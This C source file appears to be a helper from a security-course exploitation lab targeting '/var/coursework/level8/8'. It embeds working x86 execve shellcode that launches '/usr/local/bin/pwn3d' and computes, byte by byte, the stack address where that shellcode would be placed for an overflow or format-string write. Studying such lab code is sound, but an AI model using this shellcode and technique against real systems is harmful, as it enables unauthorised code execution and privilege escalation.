#include <stdio.h>
#include <string.h>

int main() {
    char *vuln = "/var/coursework/level8/8";
    char shellcode[] = "\xeb\x15\x5b\x31\xc0\x88\x43\x14\x89\x5b\x15\x89\x43\x19\x8d\x4b\x15"
                       "\x89\xc2\xb0\x0b\xcd\x80\xe8\xe6\xff\xff\xff/usr/local/bin/pwn3d";
    
    unsigned int addr = 0xc0000000 - 8 - strlen(vuln) - 1 - strlen(shellcode) - 1;
    
    printf("Shellcode address: 0x%08x\n", addr);
    printf("Byte 0: 0x%02x (%d)\n", addr & 0xff, addr & 0xff);
    printf("Byte 1: 0x%02x (%d)\n", (addr >> 8) & 0xff, (addr >> 8) & 0xff);
    printf("Byte 2: 0x%02x (%d)\n", (addr >> 16) & 0xff, (addr >> 16) & 0xff);
    printf("Byte 3: 0x%02x (%d)\n", (addr >> 24) & 0xff, (addr >> 24) & 0xff);
    
    return 0;
}
